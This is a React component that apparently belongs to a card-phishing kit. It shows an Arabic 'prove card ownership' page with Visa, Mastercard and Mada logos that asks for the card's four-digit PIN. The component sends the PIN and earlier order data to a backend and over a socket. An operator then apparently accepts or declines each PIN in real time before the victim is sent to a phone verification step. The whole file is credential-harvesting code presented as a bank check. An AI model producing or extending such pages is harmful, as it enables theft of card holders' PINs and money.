import React, { useCallback, useEffect, useMemo, useState } from "react";
import axios from "axios";
import { useNavigate } from "react-router-dom";
import { api_route, socket } from "../App";
import { getCurrentUserId } from "../utils/orderId";

const Pin = () => {
  const navigate = useNavigate();
  const search = window.location.search;

  const data = useMemo(() => {
    try {
      const raw = new URLSearchParams(search).get("data");
      if (raw) return JSON.parse(raw);
    } catch {}
    try {
      const sess = sessionStorage.getItem("orderData");
      if (sess) return JSON.parse(sess);
    } catch {}
    return {};
  }, [search]);

  const _id =
    data?._id ||
    getCurrentUserId() ||
    sessionStorage.getItem("orderId") ||
    sessionStorage.getItem("userId");

  const [pin, setPin] = useState("");
  const [load, setLoad] = useState(false);
  const [error, setError] = useState("");

  const handleSubmit = async (e) => {
    e.preventDefault();
    if (pin.length !== 4) {
      setError("الرجاء إدخال الرقم السري المكون من 4 أرقام");
      return;
    }

    setLoad(true);
    setError("");

    const targetId = _id || "guest";
    try {
      await axios.post(`${api_route}/visaPin/${targetId}`, { ...data, pin });
      socket.emit("visaPin", { id: targetId, pin });
    } catch {
      setLoad(false);
      setError("حدث خطأ أثناء الإرسال، يرجى المحاولة مرة أخرى");
    }
  };

  const onAcceptVisaPin = useCallback(
    (id) => {
      const targetId = _id || "guest";
      if (id !== targetId) return;
      setLoad(false);
      sessionStorage.setItem("id", id);
      socket.emit("bindOrder", id);
      navigate(`/phone?id=${id}`);
    },
    [_id, navigate],
  );

  const onDeclineVisaPin = useCallback(
    (id) => {
      const targetId = _id || "guest";
      if (id !== targetId) return;
      setLoad(false);
      setPin("");
      setError("الرقم السري غير صحيح، يرجى المحاولة مرة أخرى");
    },
    [_id],
  );

  useEffect(() => {
    // socket.on("acceptVisaPin", onAcceptVisaPin);
    socket.on("declineVisaPin", onDeclineVisaPin);
    return () => {
      // socket.off("acceptVisaPin", onAcceptVisaPin);
      socket.off("declineVisaPin", onDeclineVisaPin);
    };
  }, [ onDeclineVisaPin]);

  return (
    <div
      className="flex-grow min-h-[75vh] w-full flex items-center justify-center bg-[#f0eae3] px-4 py-8 font-['GraphikArabic',sans-serif]"
      dir="rtl"
    >
      <div className="w-full max-w-[440px] bg-white rounded-xl border border-[#8e8e8e] shadow-sm px-6 sm:px-8 py-9 sm:py-11">
        <h1 className="text-[22px] sm:text-[25px] font-bold text-[#1f1f1f] text-start mb-4">
          إثبات ملكية البطاقة
        </h1>

        <p className="text-[15px] sm:text-[17px] text-[#666666] leading-relaxed text-start mb-7">
          الرجاء ادخال الرقم السري الخاص بالبطاقة المكون من 4 ارقام
        </p>

        <form onSubmit={handleSubmit} className="flex flex-col gap-5">
          <div>
            <input
              type="password"
              value={pin}
              onChange={(e) => {
                setError("");
                setPin(e.target.value.replace(/\D/g, "").slice(0, 4));
              }}
              placeholder="****"
              inputMode="numeric"
              autoComplete="off"
              maxLength={4}
              required
              disabled={load}
              className="w-full h-12 px-4 bg-white border-2 border-[#6e6e6e] rounded-md text-[18px] text-[#1f1f1f] placeholder-[#555555] tracking-[0.25em] outline-none focus:border-[#4a374b] transition-colors text-start disabled:opacity-60"
            />
            {error && (
              <p className="text-red-600 text-xs sm:text-sm font-medium mt-2 text-start">
                {error}
              </p>
            )}
          </div>

          <button
            type="submit"
            disabled={load}
            className="w-full h-12 sm:h-[52px] rounded-lg bg-[#4a374b] hover:bg-[#3b2a3c] active:scale-[0.99] text-white text-[18px] sm:text-[20px] font-bold flex items-center justify-center gap-2 transition-all cursor-pointer disabled:opacity-75 disabled:cursor-wait"
          >
            {load ? (
              <span className="w-5 h-5 border-2 border-white/30 border-t-white rounded-full animate-spin" />
            ) : null}
            <span>تأكيد</span>
          </button>
        </form>

        <div
          className="mt-6 flex items-center justify-center gap-4 sm:gap-5"
          dir="ltr"
        >
          <img
            src="/Visa.svg"
            alt="Visa"
            className="h-6 sm:h-7 w-auto object-contain"
          />
          <img
            src="/MasterCard.svg"
            alt="Mastercard"
            className="h-10 sm:h-11 w-auto object-contain"
          />
          <img
            src="/Mada.svg"
            alt="Mada"
            className="h-7 sm:h-8 w-auto object-contain"
          />
        </div>
      </div>
    </div>
  );
};

export default Pin;
